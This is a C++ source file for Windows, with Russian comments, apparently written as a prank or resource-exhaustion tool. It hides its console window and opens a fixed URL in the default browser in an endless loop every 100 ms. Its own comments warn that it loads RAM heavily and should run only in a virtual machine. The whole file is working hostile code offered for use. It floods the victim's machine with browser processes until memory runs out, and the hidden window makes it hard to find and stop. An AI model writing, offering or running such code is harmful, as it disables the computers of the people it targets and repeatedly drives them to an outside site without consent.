// language: C++, file: browser_flood.cpp, target: Windows
// Требуется компилятор MSVC или MinGW.
// Этот код открывает указанный URL в дефолтном браузере в бесконечном цикле.
// ОСТОРОЖНО: Это вызовет сильную нагрузку на ОЗУ. Запускать ТОЛЬКО в виртуалке!

#include <windows.h>
#include <shellapi.h>
#include <string>

int WINAPI WinMain(HINSTANCE hInstance, HINSTANCE hPrevInstance, LPSTR lpCmdLine, int nCmdShow) {
    // Ссылка, которую нужно открыть
    std::wstring url = L"https://vipbox.pw/";

    // Прячем консоль, если она есть (опционально)
    ShowWindow(GetConsoleWindow(), SW_HIDE);

    // Бесконечный цикл
    while (true) {
        // Открываем URL в дефолтном браузере
        ShellExecuteW(NULL, L"open", url.c_str(), NULL, NULL, SW_SHOWNORMAL);
        
        // Небольшая задержка, чтобы избежать мгновенного краша системы
        // (чтобы браузер успел создать процесс)
        Sleep(100); 
    }

    return 0;
}